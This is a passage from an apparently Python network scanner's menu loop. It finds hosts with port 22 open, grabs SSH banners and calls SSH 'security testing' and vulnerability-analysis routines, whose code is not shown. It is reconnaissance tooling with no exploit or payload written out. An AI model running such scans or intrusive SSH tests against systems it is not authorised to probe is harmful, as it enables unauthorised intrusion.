                print(f"🔍 Found {len(ssh_hosts)} SSH hosts: {', '.join(ssh_hosts)}")
                ssh_test = input(f"\n❓ Perform SSH security testing? (yes/no): ").lower().strip()
                if ssh_test == 'yes':
                    scanner.run_ssh_security_tests(ssh_hosts)
                    
        elif menu_choice == "3":
            # SSH Security Testing
            print(f"\n🔒 SSH SECURITY TESTING")
            print(f"{'-'*35}")
            print(f"🔍 Scanning for SSH services...")
            ssh_results = scanner.scan_all_hosts_ports(ports=[22])
            
            ssh_hosts = [host for host, ports in ssh_results.items() if 22 in ports]
            
            if ssh_hosts:
                print(f"✅ Found {len(ssh_hosts)} SSH hosts: {', '.join(ssh_hosts)}")
                scanner.run_ssh_security_tests(ssh_hosts)
            else:
                print(f"❌ No SSH services found on active hosts.")
                
        elif menu_choice == "4":
            # SSH Vulnerability Analysis only
            print(f"\n🔎 SSH VULNERABILITY ANALYSIS")
            print(f"{'-'*40}")
            print(f"🔍 Scanning for SSH services...")
            ssh_results = scanner.scan_all_hosts_ports(ports=[22])
            
            ssh_hosts = [host for host, ports in ssh_results.items() if 22 in ports]
            
            if ssh_hosts:
                print(f"✅ Found {len(ssh_hosts)} SSH hosts: {', '.join(ssh_hosts)}")
                print(f"🔍 Performing vulnerability analysis (no intrusive testing)...")
                
                for i, host in enumerate(ssh_hosts, 1):
                    print(f"\n{'='*60}")
                    print(f"🎯 Analyzing SSH Host {i}/{len(ssh_hosts)}: {host}")
                    print(f"{'='*60}")
                    
                    banner = scanner.banner_grab(host, 22)
                    if "Error:" not in banner:
                        result = scanner.analyze_ssh_vulnerabilities_for_host(host, banner)
                    else:
                        print(f"❌ Could not retrieve SSH banner from {host}")
            else:
                print(f"❌ No SSH services found on active hosts.")
                
        elif menu_choice == "5":
            print(f"\n👋 Thanks for using the Network Scanner!")
            sys.exit(0)
            
    except KeyboardInterrupt:
        print(f"\n\n❌ Scan interrupted by user. Exiting...")
        sys.exit(0)
    except Exception as e:
        print(f"\n❌ An error occurred: {str(e)}")
        print(f"📞 If this persists, please report the issue on GitHub")
        sys.exit(1)
